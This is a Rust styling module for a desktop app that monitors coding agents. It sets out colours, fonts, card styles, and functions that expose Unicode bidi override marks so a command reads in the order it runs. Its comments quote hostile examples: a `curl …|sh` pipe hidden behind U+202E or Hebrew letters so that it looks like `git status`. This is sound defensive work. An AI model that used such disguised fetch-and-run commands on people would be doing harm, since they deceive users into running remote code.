//! The look: the colours of the logo, on cards that stand off a wall, in two modes: light
//! grey and dark. `LOOK.md` has the rules; this file is where they are kept, so that the rest
//! of the window cannot break them by accident: every colour, size, corner and shadow used
//! anywhere is named here.
//!
//! What changes with the mode is only the wall and what lies on it directly: its inks, the
//! card of what is not running, the buttons and meters on it, the shadows. The colours that
//! say what a thing is doing, and the navy view, are the same in both.

use std::{borrow::Cow, fmt::Write, fs, io, path::PathBuf, process::Command, sync::LazyLock};

use iced::{
    Background, Border, Color, Element, Font, Length, Padding, Point, Rectangle, Renderer, Shadow, Size, Theme, Vector,
    border, color,
    font::Family,
    mouse,
    overlay::menu,
    widget::{
        button, canvas, checkbox, container, pick_list, radio, scrollable, space,
        text::{self, LineHeight, Text, Wrapping},
        text_editor, text_input,
    },
};

/// Skerrie's design tokens, as constants: the colours, typefaces, text sizes, spacing steps and
/// corners that Heron shares with Skua and Init Launcher (Skerrie makes all three). `build.rs`
/// makes them from `assets/skerrie/tokens.json` when the window is built. The names below are
/// Heron's own names for them; the tones Heron mixes from them (a softer ink, a well, a card
/// of what is not running) stay Heron's and are written out further down.
mod tokens {
    use iced::{Color, color, font::Weight};

    include!(concat!(env!("OUT_DIR"), "/tokens.rs"));
}

// The eight colours of the window: the seven of the icon's squares, and ink. Each says one
// thing (see `Square`).
pub const PAPER: Color = tokens::PAPER;
pub const INK: Color = tokens::INK;
pub const NAVY: Color = tokens::NAVY;
pub const RED: Color = tokens::RED;
pub const YELLOW: Color = tokens::YELLOW;
pub const PINK: Color = tokens::PINK;
pub const MINT: Color = tokens::MINT;
pub const GREEN: Color = tokens::PINE;

// The tones of a view, the same in both modes: a view is navy.
/// What is read first in a view.
pub const ON_VIEW: Color = PAPER;
/// Facts and the names of parts in a view.
pub const ON_VIEW_SOFT: Color = color!(0xb9c3dc);
/// What a field in a view lies in: the navy a step darker, like a hollow. Also the empty part
/// of a dial.
pub const WELL: Color = color!(0x1a2d58);
/// A button in a view that is not the one thing to do next: the navy a step lighter. Also
/// what `inline code` lies on in what an agent wrote.
pub const GHOST: Color = color!(0x2e4783);
/// A line taken away in a diff: the well a step deeper, so it sinks below unchanged lines.
pub const DEEP: Color = color!(0x132247);
/// Changed words on an added line in a diff: a step lighter than `GHOST`.
pub const RISE: Color = color!(0x3d5590);

/// The waves and dials of the panel at the top of the wall, in order: the processor and the
/// PC's memory, then each graphics card. Inside the panel these colours name what is
/// measured, and the panel names them in words beside them; on cards they keep their
/// meaning of rule 2.
pub const TRACES: [Color; 3] = [PINK, MINT, YELLOW];

/// The colour of one thing in the panel: pink for the processor or the PC's memory (`None`),
/// then each graphics card by its own number, so a missing lower-numbered card never shifts
/// another card's colour.
pub fn trace_colour(card: Option<u32>) -> Color {
    TRACES[card.map_or(0, |card| card as usize + 1) % TRACES.len()]
}
/// The programs on the Usage page of History, in the order `past::Harness::ALL` names them:
/// OMP, Claude Code, then Antigravity. As in the panel, inside that page these colours name what
/// they stand for, and the page names them in a legend (LOOK.md rule 21).
pub const PROGRAMS: [Color; 3] = [PINK, MINT, YELLOW];
/// The faint lines across the waves at a quarter, a half and three quarters: navy a step
/// towards paper.
pub const GRID: Color = color!(0x364c7c);

/// The colours of the wall and of what lies on it directly, in one mode.
pub struct Palette {
    /// The wall itself.
    pub wall: Color,
    /// What is read first on the wall.
    pub ink: Color,
    /// Facts on the wall, and everything on a card of what is not running.
    pub soft: Color,
    /// A card of what is not running or ended by itself, and the button beside the main one.
    pub card: Color,
    /// What the switch between the modes lies in under the pointer.
    pub groove: Color,
    /// What shadows are made of, and how much stronger they are than in light grey.
    shade: Color,
    depth: f32,
}

/// Day workstation palette: warm 1980s Japanese studio putty-cream wall matching Heron Studio,
/// with crisp warm paper cards standing off it.
pub const LIGHT_GREY: Palette = Palette {
    wall: tokens::WALL_LIGHT,
    ink: INK,
    soft: color!(0x424842),
    card: color!(0xf5f4ec),
    groove: color!(0xd2d0c4),
    shade: color!(0x101512),
    depth: 1.15,
};

/// Night workstation palette: deep studio midnight slate echoing Heron Studio's night floor,
/// with elevated slate cards and crisp top bevel catch-lights.
pub const DARK: Palette = Palette {
    wall: tokens::WALL_DARK,
    ink: PAPER,
    soft: color!(0xb2bac6),
    card: color!(0x242933),
    groove: color!(0x2e3542),
    shade: Color::BLACK,
    depth: 2.5,
};

/// Which of the two palettes the window is in.
#[derive(Clone, Copy, PartialEq, Eq, Debug, Default)]
pub enum Mode {
    #[default]
    LightGrey,
    Dark,
}

impl Mode {
    /// Both, in the order the switch at the foot of the wall shows them, with its words.
    pub const BOTH: [(Self, &str); 2] = [(Self::LightGrey, "Light grey"), (Self::Dark, "Dark")];

    pub fn palette(self) -> &'static Palette {
        match self {
            Self::LightGrey => &LIGHT_GREY,
            Self::Dark => &DARK,
        }
    }

    /// The mode picked last in the window; before anything is picked, the one the desktop
    /// prefers; light grey when it says nothing.
    pub fn at_start() -> Self {
        let picked = choice_file().and_then(|file| fs::read_to_string(file).ok());
        picked
            .and_then(|word| Self::from_word(&word))
            .or_else(desktop)
            .unwrap_or_default()
    }

    /// Remembers `self` as the mode picked last.
    pub fn save(self) -> io::Result<()> {
        let file = choice_file().ok_or_else(|| io::Error::other("there is no home folder"))?;
        if let Some(folder) = file.parent() {
            fs::create_dir_all(folder)?;
        }
        fs::write(file, self.word())
    }

    fn word(self) -> &'static str {
        match self {
            Self::LightGrey => "light grey\n",
            Self::Dark => "dark\n",
        }
    }

    fn from_word(word: &str) -> Option<Self> {
        Self::BOTH
            .into_iter()
            .map(|(mode, _)| mode)
            .find(|mode| mode.word().trim() == word.trim())
    }
}

/// Where the mode picked last is kept: `~/.config/heron/look`.
fn choice_file() -> Option<PathBuf> {
    Some(config_dir()?.join("look"))
}

/// Where the window keeps what it remembers between starts: `~/.config/heron`.
pub fn config_dir() -> Option<PathBuf> {
    let config = std::env::var_os("XDG_CONFIG_HOME")
        .map(PathBuf::from)
        .filter(|folder| folder.is_absolute())
        .or_else(|| std::env::var_os("HOME").map(|home| PathBuf::from(home).join(".config")))?;
    Some(config.join("heron"))
}

/// What the desktop prefers, as it tells every program through its settings portal. It is
/// asked as the window opens and, where the window follows the desktop, whenever it comes to
/// the front and every ten seconds while it is in front; never waited on for more than a second.
pub fn desktop() -> Option<Mode> {
    let out = Command::new("busctl")
        .args([
            "--user",
            "--timeout=1",
            "call",
            "org.freedesktop.portal.Desktop",
            "/org/freedesktop/portal/desktop",
            "org.freedesktop.portal.Settings",
            "ReadOne",
            "ss",
            "org.freedesktop.appearance",
            "color-scheme",
        ])
        .output()
        .ok()?;
    out.status
        .success()
        .then(|| preferred(&String::from_utf8_lossy(&out.stdout)))
        .flatten()
}

/// The portal's answer, "v u 1": 1 prefers dark, 2 prefers light, 0 says nothing.
fn preferred(answer: &str) -> Option<Mode> {
    match answer.split_whitespace().last()? {
        "1" => Some(Mode::Dark),
        "2" => Some(Mode::LightGrey),
        _ => None,
    }
}

/// The Iced theme of a mode, made once: Iced asks for it on every frame.
pub fn theme(mode: Mode) -> Theme {
    static THEMES: LazyLock<[Theme; 2]> = LazyLock::new(|| {
        Mode::BOTH.map(|(mode, words)| {
            let palette = mode.palette();
            Theme::custom(
                format!("Heron, {words}"),
                iced::theme::Palette {
                    background: palette.wall,
                    text: palette.ink,
                    primary: NAVY,
                    success: GREEN,
                    warning: YELLOW,
                    danger: RED,
                },
            )
        })
    });
    THEMES[mode as usize].clone()
}

/// The palette of the mode the window is in, told by the theme every style is given.
fn palette(theme: &Theme) -> &'static Palette {
    match theme.extended_palette().is_dark {
        true => &DARK,
        false => &LIGHT_GREY,
    }
}

/// The colour some words are written in, by what they are; worked out for the mode the
/// window is in when they are drawn.
#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Tone {
    /// What is read first on the wall.
    Ink,
    /// Facts on the wall.
    Soft,
    /// Everything on a card of this colour.
    Card(Square),
    /// A colour that is the same in both modes: those of a view.
    Fixed(Color),
}

impl From<Color> for Tone {
    fn from(colour: Color) -> Self {
        Self::Fixed(colour)
    }
}

impl Tone {
    fn of(self, palette: &Palette) -> Color {
        match self {
            Self::Ink => palette.ink,
            Self::Soft => palette.soft,
            Self::Card(square) => square.ink(palette),
            Self::Fixed(colour) => colour,
        }
    }
}

/// The three sizes, far enough apart to be told from one another at a glance.
pub const SMALL: f32 = tokens::SIZE_SMALL;
pub const BODY: f32 = tokens::SIZE_BODY;
pub const LARGE: f32 = tokens::SIZE_LARGE;
/// How tall a line of the small size is, typed or not: on the spacing scale below, so that lines
/// stacked with no gap between them keep the rhythm.
pub const SMALL_LINE: f32 = 20.0;
/// Tighter line height inside the Monitor Wall's recessed CRT viewport so 6 wrapped lines fit
/// cleanly in a near-square monitor while keeping clear vertical separation between rows.
pub const CRT_LINE: f32 = 18.0;

/// Every distance in the window is one of these steps, four pixels apart, so that things line
/// up and the same kind of gap is the same everywhere (LOOK.md rule 17). Each is named by its
/// size in pixels (a test holds the names to the tokens).
pub const S4: f32 = tokens::SPACE[0];
pub const S8: f32 = tokens::SPACE[1];
pub const S12: f32 = tokens::SPACE[2];
pub const S16: f32 = tokens::SPACE[3];
pub const S20: f32 = tokens::SPACE[4];
pub const S24: f32 = tokens::SPACE[5];
pub const S28: f32 = tokens::SPACE[6];
pub const S32: f32 = tokens::SPACE[7];

/// Tight 1980s workstation hardware corners, each a step of the corner ladder the Skerrie
/// products share (2, 4, 8, 16, 24): Heron takes the three tightest. What lies inside something
/// is never rounder than what holds it.
pub const ROUND_VIEW: f32 = tokens::CORNER[2];
pub const ROUND_CARD: f32 = tokens::CORNER[1];
pub const ROUND_BUTTON: f32 = tokens::CORNER[1];
/// Room around what is typed into a field.
pub const FIELD_PAD: [f32; 2] = [S8, S12];

/// Facts, and words that can be clicked: Nunito, heavy enough to read cleanly when small.
pub const TEXT: Font = Font {
    family: Family::Name(tokens::TEXT_FAMILY),
    weight: tokens::TEXT_WEIGHT,
    ..Font::DEFAULT
};
/// The one fact of a card that is read first: what the thing is doing.
pub const STRONG: Font = Font {
    family: Family::Name(tokens::TEXT_FAMILY),
    weight: tokens::STRONG_WEIGHT,
    ..Font::DEFAULT
};
/// Names, titles and the words on buttons: crisp extra-bold geometric sans matching Studio's
/// hardware voice instead of rounded bubbles.
pub const HEAD: Font = STRONG;
/// For what is typed into a shell; fields that take a path use it too. Medium, so that it
/// is as heavy as the words around it.
pub const MONO: Font = Font {
    family: Family::Name(tokens::CODE_FAMILY),
    weight: tokens::CODE_WEIGHT,
    ..Font::DEFAULT
};
/// The product's own name, "Heron" at the top of the wall, in capitals and small letters:
/// Skerrie Round, the typeface in which every Skerrie product writes its name. It comes in one
/// weight, regular; nothing that is read as a sentence is set in it.
pub const NAME: Font = Font {
    family: Family::Name(tokens::NAME_FAMILY),
    ..Font::DEFAULT
};
/// A short maker's mark in capitals, such as the plate on the bezel of a view: Skerrie Caps,
/// Skerrie's compact name typeface. It has capitals, numbers and a few marks only, and shows
/// small letters as capitals; nothing that is read as a sentence is set in it.
pub const COMPACT: Font = Font {
    family: Family::Name(tokens::COMPACT_FAMILY),
    ..Font::DEFAULT
};

/// The typeface the window falls back on for anything not styled here.
pub const DEFAULT_FONT: Font = TEXT;

/// What a thing on the wall is doing. It decides the colour of its card.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Square {
    /// Work is going on in it right now.
    AtWork,
    /// It waits on an answer to a question.
    Asks,
    /// An agent that has finished and waits for what it is told next.
    Waits,
    /// It runs and has nothing to do.
    Runs,
    Stopped,
    /// It ended by itself and says why.
    Ended,
    /// Its view is open: it takes the view's colour.
    Open,
}

impl Square {
    /// Every one of them, in the order the key at the foot of the wall names them, and the
    /// words it uses.
    pub const KEY: [(Self, &str); 7] = [
        (Self::AtWork, "at work"),
        (Self::Asks, "asks you"),
        (Self::Waits, "waits for you"),
        (Self::Runs, "runs"),
        (Self::Stopped, "stopped"),
        (Self::Ended, "ended by itself"),
        (Self::Open, "open"),
    ];

    /// The colour of its card. Only what does not run lies on a card of the wall's own kind.
    pub fn ground(self, palette: &Palette) -> Color {
        match self {
            Self::AtWork => GREEN,
            Self::Asks => YELLOW,
            Self::Waits => PINK,
            Self::Runs => MINT,
            Self::Stopped | Self::Ended => palette.card,
            Self::Open => NAVY,
        }
    }

    /// The one ink everything on the card is written in.
    pub fn ink(self, palette: &Palette) -> Color {
        match self {
            Self::AtWork | Self::Open => PAPER,
            Self::Asks | Self::Waits | Self::Runs => INK,
            Self::Ended => palette.ink,
            Self::Stopped => palette.soft,
        }
    }

    /// The dash before the name. Red is never a ground for words: it only marks what ended.
    /// `lit`, from 0 (out) to 1 (full), is how far it shows: a thing in use blinks its dash.
    pub fn dash<'a, Message: 'a>(self, lit: f32) -> Element<'a, Message> {
        match self {
            Self::Stopped => dash(Tone::Soft, false, lit),
            Self::Ended => dash(Tone::Fixed(RED), true, lit),
            _ => dash(Tone::Card(self), true, lit),
        }
    }

    /// The card's colour in small, for the key: a square as in the logo. A red dash for what
    /// ended by itself, since its card is the same as a stopped one's.
    pub fn sample<'a, Message: 'a>(self) -> Element<'a, Message> {
        if self == Self::Ended {
            return dash(Tone::Fixed(RED), true, 1.0);
        }
        container(space())
            .width(Length::Fixed(12.0))
            .height(Length::Fixed(12.0))
            .style(move |theme: &Theme| {
                let palette = palette(theme);
                let edge = match self {
                    Self::Stopped => palette.soft,
                    _ => self.ground(palette),
                };
                container::Style {
                    background: Some(self.ground(palette).into()),
                    border: Border {
                        color: edge,
                        width: 1.0,
                        radius: 0.0.into(),
                    },
                    snap: true,
                    ..Default::default()
                }
            })
            .into()
    }
}

fn words<'a>(words: impl text::IntoFragment<'a>, size: f32, line: f32, font: Font) -> Text<'a> {
    set(drawable(words), size, line, font)
}

/// Words already made `drawable`, set in their size, line and typeface.
fn set(drawn: text::Fragment<'_>, size: f32, line: f32, font: Font) -> Text<'_> {
    iced::widget::text(drawn)
        .size(size)
        .line_height(LineHeight::Absolute(line.into()))
        .font(font)
        .wrapping(Wrapping::None)
}

/// What plain text cannot take as it is.
enum Unfit {
    /// Ends a paragraph by the Unicode bidi rules, but not a line in Iced's plain text
    /// (cosmic-text 0.15), which ends lines only at `\n` and `\r`. Inside one line, a paragraph
    /// that runs left to right beside one that runs right to left, `a` U+2029 `א`, trips an
    /// assertion in its layout: the window ends, and ends again at every start while the text
    /// is on the wall. U+2028, a line separator, is a line end too, though it trips nothing.
    Break,
    /// Turns the order text is drawn in, unseen: `git status `, U+202E, `;curl …|sh #` is drawn
    /// `git status # hs|… lruc;`, a command that looks harmless and is not the one that runs.
    /// U+070F, a Syriac mark drawn 0 px wide, runs right to left as a letter does.
    Turn,
}

fn unfit(c: char) -> Option<Unfit> {
    match c {
        '\u{1c}'..='\u{1e}' | '\u{85}' | '\u{2028}' | '\u{2029}' => Some(Unfit::Break),
        '\u{61c}' | '\u{70f}' | '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}' => {
            Some(Unfit::Turn)
        }
        _ => None,
    }
}

/// `text` as plain text draws it safely and truly: what ends a paragraph inside a line ends the
/// line, and each mark that turns text around is written out, `⟨U+202E⟩`, so that a command,
/// a path or a question reads in the order it is. Every word drawn passes here: in `words`, and
/// where a field, a list to pick from or a choice draws words of its own from elsewhere.
/// Hebrew and Arabic need none of these marks to show right to left, so their text, like
/// nearly all text, has none and is passed on as it is, with nothing copied.
pub fn drawable<'a>(text: impl text::IntoFragment<'a>) -> text::Fragment<'a> {
    rewritten(text.into_fragment(), true)
}

/// `text` with each mark that turns text around written out, `⟨U+202E⟩`, and nothing else
/// changed: for words an agent wrote that are shown outside the window, as in a notification.
pub fn marks_shown<'a>(text: impl text::IntoFragment<'a>) -> text::Fragment<'a> {
    rewritten(text.into_fragment(), false)
}

/// `text` with each mark that turns text around written out, and, with `breaks`, what ends a
/// paragraph inside a line made a line end.
fn rewritten(text: text::Fragment<'_>, breaks: bool) -> text::Fragment<'_> {
    let unfits = |c: char| match unfit(c) {
        Some(Unfit::Break) => breaks,
        Some(Unfit::Turn) => true,
        None => false,
    };
    let Some(first) = text.find(unfits) else {
        return text;
    };
    let mut drawn = String::with_capacity(text.len() + 16);
    drawn.push_str(&text[..first]);
    for c in text[first..].chars() {
        match unfit(c) {
            Some(Unfit::Break) if breaks => drawn.push('\n'),
            Some(Unfit::Turn) => {
                let _ = write!(drawn, "⟨U+{:04X}⟩", u32::from(c));
            }
            _ => drawn.push(c),
        }
    }
    drawn.into()
}

/// `text`, made `drawable`, drawn in the order it runs: for a command or a path the user decides
/// on. Letters that run right to left (Hebrew, Arabic, a mark of their class) turn the words
/// around them about, with no mark at all, so that `שלום; curl …|sh #שלום; git status` is drawn
/// `git status ;שלום# … ;שלום`; and a line that starts with one runs right to left as a whole.
/// Here each line starts with a mark that runs left to right (U+200E, drawn as nothing), and
/// one stands before and after each such letter, with its accents: every letter then stands
/// where it runs, as a terminal shows it. Where Iced breaks a line at a space between two such
/// letters it lets go of the space and the mark after the first: the mark before the second
/// still holds them in order. Text with no such letter, nearly all, is passed on as it is.
pub fn in_order<'a>(text: impl text::IntoFragment<'a>) -> text::Fragment<'a> {
    use unicode_bidi::{BidiClass, bidi_class};
    let text = drawable(text);
    let turns = |c: char| matches!(bidi_class(c), BidiClass::R | BidiClass::AL | BidiClass::AN);
    if !text.contains(turns) {
        return text;
    }
    let mut ordered = String::with_capacity(text.len() * 2);
    let mut chars = text.chars().peekable();
    let mut line_starts = true;
    while let Some(c) = chars.next() {
        if line_starts {
            ordered.push('\u{200e}');
        }
        if turns(c) && !ordered.ends_with('\u{200e}') {
            ordered.push('\u{200e}');
        }
        ordered.push(c);
        if turns(c) {
            while let Some(&accent) = chars.peek()
                && bidi_class(accent) == BidiClass::NSM
            {
                ordered.push(accent);
                chars.next();
            }
            ordered.push('\u{200e}');
        }
        // `\r\n` is one line end: the mark goes after the `\n`.
        line_starts = c == '\n' || (c == '\r' && chars.peek() != Some(&'\n'));
    }
    ordered.into()
}

/// What came from elsewhere into a field the user types in, as plain text takes it: what ends
/// a paragraph inside a line ends the line where the field has several (`lines`), else it is a
/// space. The marks that turn text around stay as they are: what is typed is sent as it is.
pub fn typable(text: &str, lines: bool) -> Cow<'_, str> {
    let breaks = |c: char| matches!(unfit(c), Some(Unfit::Break));
    if !text.contains(breaks) {
        return Cow::Borrowed(text);
    }
    let end = if lines { '\n' } else { ' ' };
    text.chars().map(|c| if breaks(c) { end } else { c }).collect()
}

/// `text` in `tone`, worked out when it is drawn.
fn toned(text: Text<'_>, tone: Tone) -> Text<'_> {
    text.style(move |theme: &Theme| text::Style {
        color: Some(tone.of(palette(theme))),
    })
}

/// A fact about something, in the small size.
pub fn fact<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(linked(text), tone.into())
}

/// A command or a path in a question the user decides on: a fact drawn in the order it runs
/// (`in_order`), whatever its letters.
pub fn ordered_fact<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(set(in_order(text), SMALL, SMALL_LINE, TEXT), tone.into())
}

/// How the words on a button that answers a question are broken into lines: between words, and
/// inside a word (a long path) that is wider than the pane.
const ANSWER_WRAPPING: Wrapping = Wrapping::WordOrGlyph;

/// The words on a button that answer a question with something to run or a path: drawn in the
/// order it runs (`in_order`), as `label` draws other words. An answer says all it allows, which
/// can take a long line: it wraps (`ANSWER_WRAPPING`), so that all of it is read in a narrow pane.
pub fn ordered_label<'a>(text: impl text::IntoFragment<'a>) -> Text<'a> {
    set(in_order(text), SMALL, SMALL_LINE, HEAD).wrapping(ANSWER_WRAPPING)
}

/// The fact read first on a card: what the thing is and what it is doing.
pub fn status<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(words(text, SMALL, SMALL_LINE, STRONG), tone.into())
}

/// Words that can be clicked. They take their colour from `link`, which changes it under
/// the pointer.
pub fn linked<'a>(text: impl text::IntoFragment<'a>) -> Text<'a> {
    words(text, SMALL, SMALL_LINE, TEXT)
}

/// The words on a button, and the name of a part of a view. They take their colour from
/// what they stand on.
pub fn label<'a>(text: impl text::IntoFragment<'a>) -> Text<'a> {
    words(text, SMALL, SMALL_LINE, HEAD)
}

/// What something is called.
pub fn name<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(words(text, BODY, 24.0, HEAD), tone.into())
}

/// What something asks about, as large as a name: a command or a path in it is drawn in the
/// order it runs (`in_order`), whatever its letters.
pub fn ordered_name<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(set(in_order(text), BODY, 24.0, HEAD), tone.into())
}

/// The product's own name (see `NAME`), as large and as tall as a name set by `name`.
pub fn product<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(words(text, BODY, 24.0, NAME), tone.into())
}

/// A maker's mark on a piece of the window's hardware (see `COMPACT`), in the small size.
pub fn maker<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(words(text, SMALL, SMALL_LINE, COMPACT), tone.into())
}

/// The name of a part of the wall, or the one name a view is about.
pub fn title<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(words(text, LARGE, 31.0, HEAD), tone.into())
}

/// Something that is typed into a shell: a command, a path, a line a program printed.
pub fn typed<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(typed_linked(text), tone.into())
}

/// Wrapped monospace prose inside a Monitor Wall CRT viewport (`drawable`, `WordOrGlyph`).
pub fn crt_text<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(
        set(drawable(text), SMALL, CRT_LINE, MONO).wrapping(Wrapping::WordOrGlyph),
        tone.into(),
    )
}

/// Wrapped monospace command/terminal line inside a Monitor Wall CRT viewport (`in_order`,
/// `WordOrGlyph`): neutralizes bidi overrides and keeps RTL characters in strict execution order
/// even when Iced breaks a long line across multiple rows.
pub fn crt_ordered<'a>(text: impl text::IntoFragment<'a>, tone: impl Into<Tone>) -> Text<'a> {
    toned(
        set(in_order(text), SMALL, CRT_LINE, MONO).wrapping(Wrapping::WordOrGlyph),
        tone.into(),
    )
}

/// A path or a command that can be clicked. Takes its colour from `link`, like `linked`.
pub fn typed_linked<'a>(text: impl text::IntoFragment<'a>) -> Text<'a> {
    words(text, SMALL, SMALL_LINE, MONO)
}

/// The dash of the logo's old, drawn name, before the name of a thing: filled for what runs,
/// an outline for what does not. `lit` is how far it shows, from 0 to 1.
fn dash<'a, Message: 'a>(tone: Tone, filled: bool, lit: f32) -> Element<'a, Message> {
    container(space())
        .width(Length::Fixed(S12))
        .height(Length::Fixed(S4))
        .style(move |theme: &Theme| {
            let ink = tone.of(palette(theme)).scale_alpha(lit);
            container::Style {
                background: filled.then_some(Background::Color(ink)),
                border: Border {
                    color: ink,
                    width: 1.0,
                    radius: 0.0.into(),
                },
                ..Default::default()
            }
        })
        .into()
}

/// How large the live sign is.
pub const LIVE: f32 = S12;

/// The live sign beside a heading: a small round light in the green of what is at work, lit
/// (a step towards white, so it shows on the dark wall and the navy panel too) inside a rim of
/// the green itself (so it shows on the light grey wall). `lit`, from 0 to 1, is how far it
/// shows while it blinks.
pub fn live<'a, Message: 'a>(lit: f32) -> Element<'a, Message> {
    container(space())
        .width(Length::Fixed(LIVE))
        .height(Length::Fixed(LIVE))
        .style(move |_: &Theme| container::Style {
            background: Some(mixed(GREEN, Color::WHITE, 0.3).scale_alpha(lit).into()),
            border: Border {
                color: GREEN.scale_alpha(lit),
                width: 2.0,
                radius: (LIVE / 2.0).into(),
            },
            snap: true,
            ..Default::default()
        })
        .into()
}

/// A small square of a wave's colour, beside its name: the same size and shape as the samples
/// in the key at the foot of the wall.
pub fn chip<'a, Message: 'a>(colour: Color) -> Element<'a, Message> {
    container(space())
        .width(Length::Fixed(S12))
        .height(Length::Fixed(S12))
        .style(move |_: &Theme| flat(colour, 0.0))
        .into()
}

/// The bright rim along the top of a wave of glass: its colour, lighter.
pub fn lighter(colour: Color) -> Color {
    mixed(colour, Color::WHITE, 0.25)
}

fn mixed(colour: Color, with: Color, share: f32) -> Color {
    let part = |from: f32, to: f32| from + (to - from) * share;
    Color::from_rgb(part(colour.r, with.r), part(colour.g, with.g), part(colour.b, with.b))
}

/// `colour` under the pointer: a little lighter.
fn lit(colour: Color) -> Color {
    mixed(colour, Color::WHITE, 0.05)
}

/// `colour` while it is pressed: a little darker.
fn pressed(colour: Color) -> Color {
    mixed(colour, Color::BLACK, 0.06)
}

/// The shadow of something that stands off its ground: how strong (in light grey), how far
/// down, how soft.
fn shade(palette: &Palette, strength: f32, down: f32, blur: f32) -> Shadow {
    Shadow {
        color: palette.shade.scale_alpha((strength * palette.depth).min(1.0)),
        offset: Vector::new(0.0, down),
        blur_radius: blur,
    }
}

/// What stands behind a raised thing, one pixel taller than its face: the wide soft shadow
/// it throws, and the light it catches along its top, which is that one pixel in a lighter
/// tone of the face. A dark face catches less light than a bright one. Both shapes are set
/// on whole pixels, or a hair of the lighter tone would show beside the face.
fn rim(face: Color, round: f32, shadow: Shadow) -> container::Style {
    let bright = 0.2126 * face.r + 0.7152 * face.g + 0.0722 * face.b > 0.4;
    container::Style {
        background: Some(mixed(face, Color::WHITE, if bright { 0.58 } else { 0.28 }).into()),
        border: border::rounded(round),
        shadow,
        snap: true,
        ..Default::default()
    }
}

/// A thing on the wall: a card of its colour that can be opened. Its rim goes around it.
pub fn card_rim(of: Square) -> impl Fn(&Theme) -> container::Style {
    move |theme| {
        let palette = palette(theme);
        rim(of.ground(palette), ROUND_CARD, shade(palette, 0.16, 9.0, 26.0))
    }
}

/// The face of a card. Under the pointer it rises, which shows in its shadow, and it sinks
/// back when pressed. Its colour is what the thing is doing, and stays.
pub fn card(of: Square) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |theme, status| {
        let palette = palette(theme);
        let face = of.ground(palette);
        let (ground, shadow) = match status {
            button::Status::Hovered => (lit(face), shade(palette, 0.30, 5.0, 12.0)),
            button::Status::Pressed => (pressed(face), shade(palette, 0.24, 0.5, 2.0)),
            _ => (face, shade(palette, 0.26, 2.0, 5.0)),
        };
        let edge = match of {
            Square::Open => mixed(NAVY, ON_VIEW_SOFT, 0.30),
            _ => mixed(face, Color::BLACK, 0.24),
        };
        button::Style {
            background: Some(ground.into()),
            text_color: of.ink(palette),
            border: Border {
                color: edge,
                width: 1.0,
                radius: ROUND_CARD.into(),
            },
            shadow,
            snap: true,
        }
    }
}

/// Button shell for a Direction B 3D-clay monitor card: rounded shadow following the Blender Cycles
/// 9-slice sculpted polymer-clay silhouette, lifting gently on hover and pressing down on click.
pub fn clay_card(of: Square) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |theme, status| {
        let palette = palette(theme);
        let face = of.ground(palette);
        let shadow = match status {
            button::Status::Hovered => shade(palette, 0.36, 7.0, 18.0),
            button::Status::Pressed => shade(palette, 0.26, 1.0, 3.0),
            _ => shade(palette, 0.24, 4.0, 12.0),
        };
        button::Style {
            background: Some(face.into()),
            text_color: of.ink(palette),
            border: border::rounded(12.0),
            shadow,
            snap: true,
        }
    }
}

/// Shadow frame around a centered 3D-clay security-monitor modal standing above the scrim.
pub fn clay_modal_shell(theme: &Theme) -> container::Style {
    container::Style {
        border: border::rounded(14.0),
        shadow: shade(palette(theme), 0.36, 14.0, 42.0),
        snap: true,
        ..Default::default()
    }
}

/// Tactile hardware Close button mounted in a clay security monitor's top bezel.
pub fn clay_modal_close(of: Square) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |theme, status| {
        let p = palette(theme);
        let face = of.ground(p);
        let ink = of.ink(p);
        let bg = match status {
            button::Status::Hovered => lit(face),
            button::Status::Pressed => pressed(face),
            _ => of.hollow(p),
        };
        button::Style {
            background: Some(bg.into()),
            text_color: ink,
            border: Border {
                color: ink.scale_alpha(0.35),
                width: 1.0,
                radius: ROUND_BUTTON.into(),
            },
            shadow: Shadow::default(),
            snap: true,
        }
    }
}
/// The ink everything on a card of `of` is written in, for what is drawn rather than written.
pub fn card_ink(of: Square, theme: &Theme) -> Color {
    of.ink(palette(theme))
}

/// The control that folds a card: only its mark shows, until the pointer comes, when a round
/// shade of the card's ink lies under it; pressed, a little more.
pub fn fold(of: Square) -> impl Fn(&Theme, button::Status) -> button::Style {
    move |theme, status| {
        let ink = of.ink(palette(theme));
        let under = match status {
            button::Status::Hovered => Some(ink.scale_alpha(0.14)),
            button::Status::Pressed => Some(ink.scale_alpha(0.24)),
            _ => None,
        };
        button::Style {
            background: under.map(Background::Color),
            text_color: ink,
            border: border::rounded(ROUND_PLATE),
            shadow: Shadow::default(),
            snap: true,
        }
    }
}

/// How deep a card's hollow looks: how much darker its floor is than the card, how dark and
/// how tall the shade under its upper lip is, and how much light its lower lip catches. A
/// floor any darker would leave ink on the mint hollow under the contrast the test asks for.
const HOLLOW_FLOOR: f32 = 0.11;
const HOLLOW_SHADE: f32 = 0.42;
pub const HOLLOW_SHADE_HEIGHT: f32 = 2.0;
const HOLLOW_LIGHT: f32 = 0.32;
/// Room around the facts in a card's hollow.
pub const HOLLOW_PAD: [f32; 2] = [S8, S12];
/// A plate in a hollow is sharper than the hollow, and its number has a little room: two
/// pixels above and below, a nudge inside a small thing, keep the plates low in the hollow.
const ROUND_PLATE: f32 = tokens::CORNER[0];
pub const PLATE_PAD: [f32; 2] = [2.0, S8];

impl Square {
    /// The floor of the hollow its facts lie in: its card's colour, a step darker.
    pub fn hollow(self, palette: &Palette) -> Color {
